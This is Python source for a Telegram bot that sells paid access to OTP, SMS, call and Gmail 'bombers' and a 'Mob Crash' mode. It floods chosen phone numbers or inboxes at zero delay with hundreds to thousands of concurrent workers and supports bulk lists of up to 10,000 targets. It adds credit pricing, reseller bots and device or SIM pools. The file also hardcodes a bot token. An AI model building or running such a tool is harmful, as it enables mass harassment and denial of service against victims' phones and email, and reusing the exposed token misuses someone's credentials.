#🗿 Bot Developer - @SHURU_33
#🔰 Developer Channel - @HUNTER_X_ORIGIN

import asyncio, json, os, time, logging, random, string, threading, re, io, ssl
from datetime import datetime
from copy import deepcopy
from collections import defaultdict

import aiohttp
try:
    import certifi
    _SSL_CTX = ssl.create_default_context(cafile=certifi.where())
except Exception:
    _SSL_CTX = True
from aiogram import Bot, Dispatcher, F, Router, BaseMiddleware
from aiogram.client.session.aiohttp import AiohttpSession
from aiogram.types import (
    Message, CallbackQuery,
    InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton,
    ChatMemberUpdated,
    FSInputFile
)
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.exceptions import TelegramBadRequest, TelegramUnauthorizedError
from bombers import run_bomber, BOMBER_STOP, API_CONFIGS
from gmail_bomber import run_gmail_bomber, GMAIL_STOP, sender_count
from mobcrash import (run_mobcrash, MODES as CRASH_MODES, DEFAULT_MODE as CRASH_DEFAULT,
                      build_lanes, hud, heat_bar)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s — %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("BlastBot")

# ========== PREMIUM EMOJI IDs ==========
EMOJI_FIRE = "5289722755871162900"      # 🔥
EMOJI_STAR = "5372849966689566579"      # ⭐
EMOJI_ROCKET = "5359664288241829619"    # 🚀
EMOJI_CROWN = "6237927637906364256"     # 👑
EMOJI_SHIELD = "6235476345451716705"    # 🛡
EMOJI_MONEY = "6244678063775289843"     # 💰
EMOJI_PHONE = "6239930832128056797"     # 📱
EMOJI_CHECK = "4958689671950369798"     # ✅
EMOJI_CROSS = "4958900559139570572"     # ❌
EMOJI_WARNING = "4958526153955476488"   # ⚠️
EMOJI_LOCK = "4956719506027185156"      # 🔒
EMOJI_GIFT = "5084613633418199991"      # 🎁
EMOJI_BELL = "5098265504796115765"      # 🔔
EMOJI_GEAR = "5116414868357907335"      # ⚙️
EMOJI_VIDEO = "5372849966689566579"     # 📹

FIRE_EFFECT_ID = "5104841245755180586"

SMALL_CAPS_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
    "ᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢ0123456789"
)

def sc(text: str) -> str:
    return text.translate(SMALL_CAPS_MAP)

def em(emoji_id: str, fallback: str = "⭐") -> str:
    if emoji_id:
        return f'<tg-emoji emoji-id="{emoji_id}">{fallback}</tg-emoji>'
    return fallback

# ================= UI/UX THEME ENGINE — KHATARNAK LOOK =================
_UI_FRAMES = ["◐", "◓", "◑", "◒"]
_UI_SPARKS = ["🔥", "⚡", "💥", "🔱"]

def ui_frame() -> str:
    """Rotating engine frame — progress cards me motion ka feel deta hai."""
    return _UI_FRAMES[int(time.time() * 4) % 4]

def ui_spark() -> str:
    return _UI_SPARKS[int(time.time()) % 4]

def ui_line(char: str = "─", width: int = 26) -> str:
    return f"<code>{char * width}</code>"

def ui_top(title: str, icon: str = "💣", pulse: bool = True) -> str:
    """Framed panel header for that heavy 'control room' look."""
    tail = f"  <b>{ui_spark()}</b>" if pulse else ""
    return (
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> {icon} <b>{title}</b>{tail}\n"
        "<code>╰──────────────────────────╯</code>"
    )

def ui_section(title: str, icon: str = "▸") -> str:
    return f"\n{icon} <b>{title}</b>"

def ui_kv(label: str, value: str, icon: str = "▪") -> str:
    return f"  {icon} <b>{label}</b> ▸ {value}"

def ui_bar(frac: float, width: int = 14, filled: str = "▰", empty: str = "▱") -> str:
    frac = max(0.0, min(1.0, frac))
    n = int(frac * width)
    return filled * n + empty * (width - n)

def ui_bigbar(frac: float, width: int = 16) -> str:
    """Chunky double bar — progress ka heavy feel."""
    frac = max(0.0, min(1.0, frac))
    n = int(frac * width)
    return "█" * n + "░" * (width - n)

def _esc(s) -> str:
    return str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def _strip_tags(s) -> str:
    return re.sub(r"<[^>]+>", "", str(s))


def ui_table(rows, head=("📊 FIELD", "💎 VALUE")) -> str:
    """Monospace <pre> table — reference-style access key / metrics card."""
    rows = [(_esc(_strip_tags(a)), _esc(_strip_tags(b))) for a, b in rows]
    lw = max([len(head[0])] + [len(a) for a, _ in rows]) + 2
    out = [f"{head[0].ljust(lw)}┃ {head[1]}", "━" * lw + "╋" + "━" * (len(head[1]) + 2)]
    for a, b in rows:
        out.append(f"{a.ljust(lw)}┃ {b}")
    return "<pre>" + "\n".join(out) + "</pre>"


def ui_hero(title: str, tagline: str, icon: str = "💣") -> str:
    return (
        f"{icon} <b>{title}</b>  {ui_spark()}\n"
        f"💎 <b>{tagline}</b>"
    )


def btn(text: str, callback_data: str, emoji_id: str = None, fallback_emoji: str = "", style: str = None) -> InlineKeyboardButton:
    label = f"{fallback_emoji} {sc(text)}".strip() if fallback_emoji else sc(text)
    kw = {"style": style} if style else {}
    return InlineKeyboardButton(text=label, callback_data=callback_data, **kw)

def btn_url(text: str, url: str, emoji_id: str = None, fallback_emoji: str = "", style: str = None) -> InlineKeyboardButton:
    label = f"{fallback_emoji} {sc(text)}".strip() if fallback_emoji else sc(text)
    kw = {"style": style} if style else {}
    return InlineKeyboardButton(text=label, url=url, **kw)

def style_btn(text: str, style: str = "primary", request_contact: bool = False, request_location: bool = False) -> KeyboardButton:
    kb_btn = KeyboardButton(text=sc(text), request_contact=request_contact, request_location=request_location)
    if style in ["primary", "success", "danger"]:
        setattr(kb_btn, "style", style)
    return kb_btn

def default_reply_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup(
        keyboard=[
            [style_btn("🚀 Start Blast", style="success"), style_btn("📹 Videos", style="primary")],
            [style_btn("💥 OTP Bomber", style="danger"), style_btn("📞 Call Bomber", style="primary")],
            [style_btn("📧 Gmail Bomber", style="primary"), style_btn("🧨 Mob Crash", style="danger")],
            [style_btn("💰 Credits", style="primary"), style_btn("🛑 Stop Blast", style="danger")]
        ],
        resize_keyboard=True
    )

# @SHURU_33 is the owner (ID: 8611613363)
# Fallback IDs kept for safety during first boot
MAIN_OWNER = 8611613363   # Will be overridden from blast_data.json owners list
SUPER_ADMIN_NAME = "@SHURU_33"
SUPER_ADMIN_LINK = "https://t.me/SHURU_33"
SUPER_ADMINS = [8611613363]  # Both old + new owners kept

BOT_TOKEN = "8661839967:AAFtsxJAh9ftBhVmz1vkLkWkor8WnkKEp_Y"

# Multiple intro videos — one picked at random each time
_VIDEO_BASE = os.path.dirname(os.path.abspath(__file__))
_VIDEO_ALT  = r"C:\Users\Vivek\Desktop\bc"
def _vp(name):
    p = os.path.join(_VIDEO_BASE, name)
    return p if os.path.exists(p) else os.path.join(_VIDEO_ALT, name)

DEFAULT_VIDEO_PATHS = [
    _vp("video6296365027360253418.mp4"),
    _vp("video6296365027360253419.mp4"),
    _vp("video6296365027360253420.mp4"),
    _vp("document_6296438462711079162.mp4"),  # fallback
]
DEFAULT_VIDEO_PATH = next((p for p in DEFAULT_VIDEO_PATHS if os.path.exists(p)), None)

# Cache per video path so each video gets its own file_id
CACHED_VIDEO_FILE_IDS: dict = {}  # path -> telegram file_id
CACHED_VIDEO_FILE_ID = ""  # keep for legacy compat
LOG_CHANNEL_ID = -1004388932352

_DATA_FILE = "blast_data.json"
_VERSION = "💣 𝐒𝐇𝐔𝐑𝐔 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑"
_PROGRESS_UPDATE_INTERVAL = 1.0
_SEND_DELAY = 0.0  # HYPERSPEED: Absolute zero delay
_BACKGROUND_SCAN_INTERVAL = 30.0  # Scan every 30s — CPU bachta hai, replies fast rehte hain

SPEED_FAST   = 0.0    # NO delay — maximum fire rate
SPEED_MEDIUM = 0.0    # NO delay — still full speed
SPEED_SLOW   = 0.01   # minimal 10ms between sends
SPEED_DEFAULT = SPEED_FAST

# ===== ULTRA FIRE ENGINE v2 SETTINGS =====
_ULTRA_WORKERS     = 300     # Continuous worker pool — no burst barriers
_HITS_PER_DEVICE   = 5       # Custom SMS bomber: har device/sim 5x per cycle
_ULTRA_SEM_LIMIT   = 600     # legacy compat
_ULTRA_BURST_SLEEP = 0.05    # legacy compat
_ULTRA_FB_TIMEOUT  = 5       # Per-request Firebase timeout (seconds)

# ===== HIGH-CAPACITY BULK ENGINE SETTINGS =====
MAX_BULK_NUMBERS   = 10000   # Support up to 10,000 targets in one bulk blast
_BULK_SEM_LIMIT    = 2000    # 2,000 concurrent connections for 500–1000+ numbers in 10–20s
_BULK_FB_TIMEOUT   = 2.5     # Fast fail timeout on dead endpoints (seconds)
_BULK_CONNECT_TO   = 1.0     # Fast TCP/TLS connect timeout
# ==========================================


# 3D Rocket / Aeroplane Launch Animation Effect
ROCKET_EFFECT_ID = "5046509860389126442" # Telegram Premium Celebration / Launch Effect

async def send_fire_effect_private(bot: Bot, chat_id: int):
    # Disabled network spam to keep bot 100% fast
    return


async def send_channel_log(bot: Bot, text: str):
    try:
        await bot.send_message(LOG_CHANNEL_ID, text, parse_mode="HTML")
    except Exception as e:
        log.error(f"Failed to send channel log: {e}")

class UserSession:
    __slots__ = ['uid', 'cancelled', 'sent', 'failed', 'task', 'start_time', 'lock', 'number', 'target_uid', 'error_summary', 'extra']

    def __init__(self, uid: int):
        self.uid = uid
        self.cancelled = False
        self.sent = 0
        self.failed = 0
        self.task = None
        self.start_time = time.time()
        self.lock = asyncio.Lock()
        self.number = None
        self.target_uid = None
        self.error_summary = ""
        self.extra = {}

USER_SESSIONS = {}
SESSIONS_LOCK = asyncio.Lock()

def _session_key(bot: "Bot", uid: int) -> str:
    """Unique session key per bot+user so main bot and reseller bots never collide."""
    bot_id = getattr(bot, "id", None)
    return f"{bot_id}:{uid}" if bot_id else str(uid)
CACHED_DEVICES = []
LAST_SCAN_TIME = 0
SCANNING_IN_PROGRESS = False
SCAN_STATUS = f"{em(EMOJI_WARNING, '⏳')} ɴᴏᴛ sᴛᴀʀᴛᴇᴅ"
DEVICE_HEALTH_LOG = []
FB_DEVICE_COUNTS = {}
SCAN_LOCK = asyncio.Lock()
PROTECTED_NUMBERS = {}
DEAD_FB_CACHE = {}     # {fb_id: timestamp_retry_after} — short TTL, never 15m wipe
FB_FAIL_STREAK = {}    # {fb_id: consecutive_timeout_count}
FB_WRITE_CACHE = {}    # {fb_id: (is_writable: bool, expires_at: float)}
LAST_FB_DEVICES = {}   # {fb_id: [device_dicts]} — retain live devices across transient lag
LAST_FB_SEEN = {}      # {fb_id: timestamp}
RESELLER_BOTS = {}     # {uid: asyncio.Task} — running child bot tasks

def _extract_sim_slots(sims) -> list[int]:
    """Safely normalize sims (list[dict], dict, list[int], etc.) into integer slot list."""
    if not sims:
        return [0]
    slots = []
    items = list(sims.values()) if isinstance(sims, dict) else (sims if isinstance(sims, list) else [])
    for item in items:
        if isinstance(item, dict):
            val = item.get("simSlotIndex", item.get("slot", item.get("sim", 0)))
            try:
                slots.append(int(val))
            except Exception:
                slots.append(0)
        elif isinstance(item, (int, float)):
            slots.append(int(item))
        elif isinstance(item, str) and item.isdigit():
            slots.append(int(item))
    return slots or [0]

class S(StatesGroup):
    send_number = State()
    send_message = State()
    send_speed = State()
    send_count = State()
    owner_send_number = State()
    owner_send_message = State()
    owner_send_speed = State()
    owner_send_count = State()
    admin_send_number = State()
    admin_send_message = State()
    admin_send_speed = State()
    admin_send_count = State()
    otp_number = State()
    otp_duration = State()
    crash_number = State()
    crash_mode = State()
    crash_duration = State()
    gmail_addr = State()
    gmail_duration = State()
    call_number = State()
    call_duration = State()
    redeem_code = State()
    add_firebase = State()
    add_firebase_file = State()  # 🌟 NEW STATE FOR TXT FILE UPLOAD
    add_owner = State()
    add_admin = State()
    ban_user = State()
    unban_user = State()
    broadcast = State()
    fj_add_channel = State()
    fj_add_link = State()
    add_plan_name = State()
    add_plan_price = State()
    add_plan_credits = State()
    add_plan_link = State()
    add_credits_uid = State()
    add_credits_amount = State()
    deduct_credits_uid = State()
    deduct_credits_amount = State()
    gen_redeem_credits = State()
    gen_redeem_uses = State()
    set_ref_credits = State()
    protect_number = State()
    track_number = State()
    transfer_credits_uid = State()
    transfer_credits_amount = State()
    add_all_credits_amount = State()
    deduct_all_credits_amount = State()
    add_video = State()
    access_uid = State()
    access_days = State()
    access_del_uid = State()
    send_duration_custom = State()
    owner_send_duration_custom = State()
    admin_send_duration_custom = State()
    # Bulk blast states
    send_numbers_bulk = State()
    # Resell system states
    resell_brand = State()
    resell_owner_chat_id = State()
    resell_owner_username = State()
    resell_expiry = State()
    resell_bot_token = State()

def _default_data() -> dict:
    return {
        "owners": [MAIN_OWNER],
        "admins": [],
        "banned": [],
        "free_mode": False,
        "approved": [],
        "user_access": {},
        "firebases": [],
        "users": {},
        "stats": {"total_sent": 0, "total_failed": 0, "api_usage": {}},
        "premium": {"ref_credits": 3},
        "force_join": {"enabled": False, "channels": []},
        "pricing": {"plans": []},
        "redeem_codes": {},
        "settings": {"ref_credits": 3, "max_owners": 6},
        "sms_history": {},
        "activity_log": [],
        "protected_numbers": {},
        "videos": [],
        "resellers": {},
        "dead_fb_cache": {}
    }

_DATA_CACHE = None
_CACHE_LOCK = threading.Lock()
_LAST_SAVE_TIME = 0

def load() -> dict:
    global _DATA_CACHE, CACHED_VIDEO_FILE_ID
    with _CACHE_LOCK:
        if _DATA_CACHE is not None:
            return _DATA_CACHE

        if os.path.exists(_DATA_FILE):
            try:
                with open(_DATA_FILE, "r", encoding="utf-8") as f:
                    data = json.load(f)
                default = _default_data()
                for k, v in default.items():
                    if k not in data:
                        data[k] = v
                if not CACHED_VIDEO_FILE_ID and data.get("cached_video_file_id"):
                    CACHED_VIDEO_FILE_ID = data.get("cached_video_file_id")
                if "user_access" not in data:
                    data["user_access"] = {}
                if MAIN_OWNER not in data.get("owners", []):
                    data["owners"].insert(0, MAIN_OWNER)
                for uid_str, u in data.get("users", {}).items():
                    if "credits" not in u:
                        u["credits"] = 0
                    if "sms_history" not in u:
                        u["sms_history"] = []
                global PROTECTED_NUMBERS
                PROTECTED_NUMBERS = data.get("protected_numbers", {})
                _DATA_CACHE = data
                return _DATA_CACHE
            except Exception as e:
                log.error(f"Load error: {e}")
        d = _default_data()
        _DATA_CACHE = d
        save(d)
        return _DATA_CACHE

def save(d: dict):
    global _DATA_CACHE
    with _CACHE_LOCK:
        _DATA_CACHE = d
        temp_file = _DATA_FILE + ".tmp"
        try:
            with open(temp_file, "w", encoding="utf-8") as f:
                json.dump(d, f, ensure_ascii=False)
            os.replace(temp_file, _DATA_FILE)
        except Exception as e:
            log.error(f"Atomic save error: {e}")

def reg_user(uid: int, name: str, d: dict, username: str = None) -> bool:
    k = str(uid)
    if k not in d["users"]:
        d["users"][k] = {
            "name": name, "username": username, "uses": 0, "credits": 0,
            "joined_at": int(time.time()),
            "refer_code": None, "referred_by": None,
            "sms_history": []
        }
        return True
    else:
        if username and not d["users"][k].get("username"):
            d["users"][k]["username"] = username
    return False

def log_activity(d: dict, action: str, uid: int, details: str = ""):
    d.setdefault("activity_log", []).append({
        "timestamp": int(time.time()), "uid": uid, "action": action, "details": details
    })
    if len(d["activity_log"]) > 1000:
        d["activity_log"] = d["activity_log"][-1000:]

def is_main_owner(uid: int) -> bool:
    return uid == MAIN_OWNER

def is_owner(uid: int, d: dict) -> bool:
    if uid in d.get("owners", [MAIN_OWNER]) or uid in SUPER_ADMINS:
        return True
    u = d.get("users", {}).get(str(uid), {})
    uname = str(u.get("username", "")).lower().replace("@", "").strip()
    if uname in ("shuru_33", "shuru33", "brijesh_21"):
        if uid not in d.setdefault("owners", []):
            d["owners"].append(uid)
            save(d)
        return True
    return False

def is_admin(uid: int, d: dict) -> bool:
    return is_owner(uid, d) or uid in d.get("admins", [])

def is_banned(uid: int, d: dict) -> bool:
    return uid in d.get("banned", [])

def get_user_expiry(uid: int, d: dict) -> int:
    k = str(uid)
    exp = d.get("user_access", {}).get(k, 0)
    if not exp:
        exp = d.get("users", {}).get(k, {}).get("expires_at", 0)
    return int(exp) if exp else 0

def fmt_duration_left(exp_ts: int) -> str:
    now = int(time.time())
    diff = exp_ts - now
    if diff <= 0:
        return "Expired"
    days = diff // 86400
    hours = (diff % 86400) // 3600
    minutes = (diff % 3600) // 60
    if days > 0:
        return f"{days}d {hours}h"
    elif hours > 0:
        return f"{hours}h {minutes}m"
    return f"{minutes}m"

def is_access_valid(uid: int, d: dict) -> bool:
    if is_admin(uid, d):
        return True
    exp = get_user_expiry(uid, d)
    return exp > int(time.time())

def set_user_access(uid: int, days: float, d: dict) -> int:
    uid_str = str(uid)
    now = int(time.time())
    current_exp = get_user_expiry(uid, d)
    base_time = max(now, current_exp)
    new_exp = int(base_time + int(days * 86400))
    d.setdefault("user_access", {})[uid_str] = new_exp
    if uid_str in d.get("users", {}):
        d["users"][uid_str]["expires_at"] = new_exp
    save(d)
    return new_exp

def remove_user_access(uid: int, d: dict) -> bool:
    uid_str = str(uid)
    removed = False
    if "user_access" in d and uid_str in d["user_access"]:
        del d["user_access"][uid_str]
        removed = True
    if uid_str in d.get("users", {}) and "expires_at" in d["users"][uid_str]:
        d["users"][uid_str]["expires_at"] = 0
        removed = True
    if removed:
        save(d)
    return removed

def get_access_denied_text(uid: int, d: dict) -> str:
    exp = get_user_expiry(uid, d)
    now = int(time.time())
    if exp > 0 and exp <= now:
        return (
            f"╭━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╮\n"
            f"┃    ⏳ 𝐀𝐂𝐂𝐄𝐒𝐒 𝐄𝐗𝐏𝐈𝐑𝐄𝐃 ⏳    \n"
            f"╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
            f"┌── ⟨ 🔒 𝐒𝐔𝐁𝐒𝐂𝐑𝐈𝐏𝐓𝐈𝐎𝐍 ⟩ ────────┐\n"
            f"│ 🆔 𝐔𝐬𝐞𝐫 𝐈𝐃 : <code>{uid}</code>\n"
            f"│ ⚠️ 𝐄𝐱𝐩𝐢𝐫𝐞𝐝 : <code>{fmt_time(exp)}</code>\n"
            f"└───────────────────────────────┘\n\n"
            f"💬 <i>Aapka subscription khatam ho chuka hai.</i>\n\n"
            f"👉 <i>Renew karane ke liye Admin / Owner se contact karein:</i>\n"
            f"👑 <b>Owner:</b> {SUPER_ADMIN_NAME}"
        )
    return (
        f"╭━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╮\n"
        f"┃    ⛔ 𝐀𝐂𝐂𝐄𝐒𝐒 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃 ⛔    \n"
        f"╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        f"┌── ⟨ 🔒 𝐒𝐔𝐁𝐒𝐂𝐑𝐈𝐏𝐓𝐈𝐎𝐍 ⟩ ────────┐\n"
        f"│ 🆔 𝐔𝐬𝐞𝐫 𝐈𝐃 : <code>{uid}</code>\n"
        f"│ ⚠️ 𝐒𝐭𝐚𝐭𝐮𝐬  : ❌ 𝐍𝐎 𝐀𝐂𝐓𝐈𝐕𝐄 𝐏𝐋𝐀𝐍\n"
        f"└───────────────────────────────┘\n\n"
        f"💬 <i>Is bot ko use karne ke liye validity access chahiye.</i>\n\n"
        f"👉 <i>Apna Chat ID Admin ya Owner ko bhejein:</i>\n"
        f"👑 <b>Owner:</b> {SUPER_ADMIN_NAME}"
    )

def can_use(uid: int, d: dict) -> bool:
    if is_banned(uid, d):
        return False
    if is_admin(uid, d):
        return True
    if is_access_valid(uid, d):
        return True
    if d.get("free_mode"):
        return True
    if uid in d.get("approved", []):
        return True
    return False

def role_tag(uid: int, d: dict) -> str:
    if is_main_owner(uid): return f"{em(EMOJI_CROWN, '👑')} ᴍᴀɪɴ ᴏᴡɴᴇʀ"
    if is_owner(uid, d): return f"{em(EMOJI_CROWN, '🔱')} ᴏᴡɴᴇʀ"
    if uid in d.get("admins", []): return f"{em(EMOJI_SHIELD, '🛡')} ᴀᴅᴍɪɴ"
    exp = get_user_expiry(uid, d)
    now = int(time.time())
    if exp > now: return f"{em(EMOJI_CHECK, '⏳')} ᴀᴄᴛɪᴠᴇ ({fmt_duration_left(exp)})"
    if exp > 0 and exp <= now: return f"{em(EMOJI_CROSS, '⌛')} ᴇxᴘɪʀᴇᴅ"
    if uid in d.get("approved", []): return f"{em(EMOJI_CHECK, '✅')} ᴀᴘᴘʀᴏᴠᴇᴅ"
    if d.get("free_mode"): return f"{em(EMOJI_GIFT, '🆓')} ғʀᴇᴇ ᴜsᴇʀ"
    return f"{em(EMOJI_CROSS, '❌')} ɴᴏ ᴀᴄᴄᴇss"

def get_user_credits(uid: int, d: dict) -> int:
    return d.get("users", {}).get(str(uid), {}).get("credits", 0)

def add_credits(uid: int, amount: int, d: dict):
    k = str(uid)
    if k not in d.get("users", {}):
        d["users"][k] = {"credits": 0}
    d["users"][k]["credits"] = d["users"][k].get("credits", 0) + amount

def deduct_credits(uid: int, amount: int, d: dict) -> bool:
    k = str(uid)
    if k in d.get("users", {}):
        current = d["users"][k].get("credits", 0)
        if current >= amount:
            d["users"][k]["credits"] = current - amount
            return True
    return False

def generate_user_refer_code(uid: int, d: dict) -> str:
    k = str(uid)
    if k in d.get("users", {}) and d["users"][k].get("refer_code"):
        return d["users"][k]["refer_code"]
    while True:
        code = "REF" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
        exists = any(u.get("refer_code") == code for u in d.get("users", {}).values())
        if not exists:
            break
    if k in d.get("users", {}):
        d["users"][k]["refer_code"] = code
    return code

def process_referral(new_uid: int, code: str, d: dict) -> tuple:
    referrer_uid = None
    for uid_str, udata in d.get("users", {}).items():
        if udata.get("refer_code") == code:
            referrer_uid = int(uid_str)
            break
    if not referrer_uid:
        return False, f"{em(EMOJI_CROSS, '❌')} ɪɴᴠᴀʟɪᴅ ʀᴇғᴇʀʀᴀʟ ᴄᴏᴅᴇ!", None
    if referrer_uid == new_uid:
        return False, f"{em(EMOJI_CROSS, '❌')} ᴀᴘɴᴀ ᴄᴏᴅᴇ ᴋʜᴜᴅ ᴜsᴇ ɴᴀʜɪɴ ᴋᴀʀ sᴀᴋᴛᴇ!", None
    if d["users"].get(str(new_uid), {}).get("referred_by"):
        return False, f"{em(EMOJI_CROSS, '❌')} ᴀᴀᴘ ᴘᴇʜʟᴇ sᴇ ʀᴇғᴇʀ ʜᴏ ᴄʜᴜᴋᴇ ʜᴀɪɴ!", None
    ref_credits = d.get("settings", {}).get("ref_credits", 3)
    add_credits(new_uid, ref_credits, d)
    add_credits(referrer_uid, ref_credits, d)
    d["users"][str(new_uid)]["referred_by"] = referrer_uid
    save(d)
    return True, f"{em(EMOJI_GIFT, '🎉')} ᴡᴇʟᴄᴏᴍE! ᴀᴀᴘᴋᴏ {ref_credits} ᴄʀᴇᴅɪᴛs ᴍɪʟᴇ ʜᴀɪɴ!", referrer_uid

_VIDEO_DEAD = False

async def send_random_video(bot: Bot, chat_id: int, caption: str = "", reply_markup=None):
    """Pick a random video each call; use per-bot cached file_id if available, else upload from disk."""
    global CACHED_VIDEO_FILE_IDS, _VIDEO_DEAD
    if _VIDEO_DEAD:
        return None
    bot_id = getattr(bot, "id", 0)
    available = [p for p in DEFAULT_VIDEO_PATHS if os.path.exists(p)]
    chosen_path = random.choice(available) if available else None
    cache_key = f"{bot_id}:{chosen_path}" if chosen_path else None

    video_source = None
    if cache_key and cache_key in CACHED_VIDEO_FILE_IDS:
        video_source = CACHED_VIDEO_FILE_IDS[cache_key]
    elif chosen_path:
        video_source = FSInputFile(chosen_path)

    if not video_source and str(BOT_TOKEN).startswith(f"{bot_id}:"):
        d = load()
        vid_ids = d.get("video_file_ids", [])
        if vid_ids:
            video_source = random.choice(vid_ids)
        elif d.get("videos"):
            video_source = random.choice(d["videos"])

    if video_source:
        try:
            sent = await bot.send_video(chat_id, video=video_source, caption=caption, parse_mode="HTML", reply_markup=reply_markup)
            if sent and sent.video and cache_key:
                CACHED_VIDEO_FILE_IDS[cache_key] = sent.video.file_id
                if str(BOT_TOKEN).startswith(f"{bot_id}:"):
                    try:
                        d = load()
                        d.setdefault("video_file_ids", [])
                        fid = sent.video.file_id
                        if fid not in d["video_file_ids"]:
                            d["video_file_ids"].append(fid)
                        save(d)
                    except Exception:
                        pass
            return sent
        except Exception as e:
            log.error(f"Failed to send video: {e}")
            _VIDEO_DEAD = True  # dobara try nahi -> /start ek call me fast

def kb(*rows) -> InlineKeyboardMarkup:
    out = []
    for row in rows:
        line = []
        for item in row:
            if len(item) == 3:
                t, c, st = item
                line.append(InlineKeyboardButton(text=t, callback_data=c, style=st))
            else:
                t, c = item
                line.append(InlineKeyboardButton(text=t, callback_data=c))
        out.append(line)
    return InlineKeyboardMarkup(inline_keyboard=out)


DURATION_OPTIONS = [
    ("⚡ 1 ᴍɪɴ",   60),
    ("⚡ 5 ᴍɪɴ",   300),
    ("⚡ 10 ᴍɪɴ",  600),
    ("⚡ 30 ᴍɪɴ",  1800),
    ("⏱ 1 ʜʀ",    3600),
    ("⏱ 6 ʜʀ",    21600),
    ("⏱ 12 ʜʀ",   43200),
    ("📅 1 ᴅᴀʏ",   86400),
]

# Credit cost per duration for regular users (non-premium)
DURATION_CREDIT_COSTS = {
    60:    500,      # 1 min  = 500 CR
    300:   2000,     # 5 min  = 2,000 CR
    600:   5000,     # 10 min = 5,000 CR
    1800:  50000,    # 30 min = 50,000 CR
    3600:  100000,   # 1 hr   = 100,000 CR
}
CREDIT_PER_MIN = 500  # Custom duration: 500 CR per minute

def calc_credit_cost(duration_secs: int) -> int:
    """Return credit cost for a given duration in seconds."""
    if duration_secs in DURATION_CREDIT_COSTS:
        return DURATION_CREDIT_COSTS[duration_secs]
    mins = max(1, duration_secs / 60)
    return max(500, int(mins * CREDIT_PER_MIN))

def duration_kb(prefix: str) -> InlineKeyboardMarkup:
    rows = []
    opts = DURATION_OPTIONS
    show_credits = (prefix == "user")
    for i in range(0, len(opts), 2):
        row = []
        for label, secs in opts[i:i+2]:
            if show_credits:
                cost = calc_credit_cost(secs)
                cost_str = f"{cost // 1000}K" if cost >= 1000 else str(cost)
                display = f"{label} ({cost_str} CR)"
            else:
                display = label
            row.append(InlineKeyboardButton(text=display, callback_data=f"{prefix}:dur:{secs}", style="success" if secs == opts[0][1] else "primary"))
        rows.append(row)
    custom_label = "✍️ Cᴜsᴛᴏᴍ Tɪᴍᴇ (500 CR/ᴍɪɴ)" if show_credits else "✍️ Cᴜsᴛᴏᴍ Tɪᴍᴇ"
    rows.append([
        InlineKeyboardButton(text=custom_label, callback_data=f"{prefix}:dur:custom", style="primary"),
        InlineKeyboardButton(text="❌ Cᴀɴᴄᴇʟ", callback_data=f"{prefix}:home", style="danger")
    ])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def bulk_duration_kb(prefix: str, show_credits: bool = True) -> InlineKeyboardMarkup:
    """Duration options tailored for high-speed bulk blast (includes 1-Round & fast 15s/30s)."""
    bulk_opts = [
        ("⚡ 1 Rᴏᴜɴᴅ (Aʟʟ)", 0),
        ("⚡ 15 Sᴇᴄ",         15),
        ("⚡ 30 Sᴇᴄ",         30),
        ("⚡ 1 ᴍɪɴ",          60),
        ("⚡ 5 ᴍɪɴ",          300),
        ("⚡ 10 ᴍɪɴ",         600),
        ("⚡ 30 ᴍɪɴ",         1800),
        ("⏱ 1 ʜʀ",           3600),
    ]
    rows = []
    for i in range(0, len(bulk_opts), 2):
        row = []
        for label, secs in bulk_opts[i:i+2]:
            if show_credits:
                cost = calc_credit_cost(secs if secs > 0 else 60)
                cost_str = f"{cost // 1000}K" if cost >= 1000 else str(cost)
                display = f"{label} ({cost_str} CR)"
            else:
                display = label
            row.append(InlineKeyboardButton(text=display, callback_data=f"{prefix}:dur:{secs}", style="success" if secs == 0 else "primary"))
        rows.append(row)
    custom_label = "✍️ Cᴜsᴛᴏᴍ Tɪᴍᴇ (500 CR/ᴍɪɴ)" if show_credits else "✍️ Cᴜsᴛᴏᴍ Tɪᴍᴇ"
    rows.append([
        InlineKeyboardButton(text=custom_label, callback_data=f"{prefix}:dur:custom", style="primary"),
        InlineKeyboardButton(text="❌ Cᴀɴᴄᴇʟ", callback_data=f"{prefix}:home", style="danger")
    ])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def parse_bulk_numbers(raw_text: str, protected_nums: dict = None, allow_protected: bool = False, limit: int = MAX_BULK_NUMBERS) -> tuple[list[str], int]:
    """
    Parse up to `limit` unique phone numbers from text/file content.
    Supports comma, semicolon, newline, tab, and space-separated numbers.
    Returns (numbers_list, total_valid_found_before_cap).
    """
    if not raw_text:
        return [], 0
    protected_nums = protected_nums or {}
    # Split on delimiters first (comma, newline, semicolon, tab)
    chunks = re.split(r"[,\n\r;\t]+", raw_text)
    tokens = []
    for ch in chunks:
        ch = ch.strip()
        if not ch:
            continue
        # If chunk contains multiple whitespace-separated phone tokens, split them too
        parts = ch.split()
        if len(parts) > 1 and sum(1 for p in parts if len(re.sub(r"\D", "", p)) >= 7) > 1:
            tokens.extend(parts)
        else:
            tokens.append(ch)

    seen = set()
    numbers = []
    total_valid = 0
    for tok in tokens:
        cleaned = re.sub(r"[\s\-()]+", "", tok)
        if not cleaned:
            continue
        digits = cleaned.lstrip("+")
        if digits.isdigit() and 7 <= len(digits) <= 15:
            norm = ("+" + digits) if cleaned.startswith("+") else digits
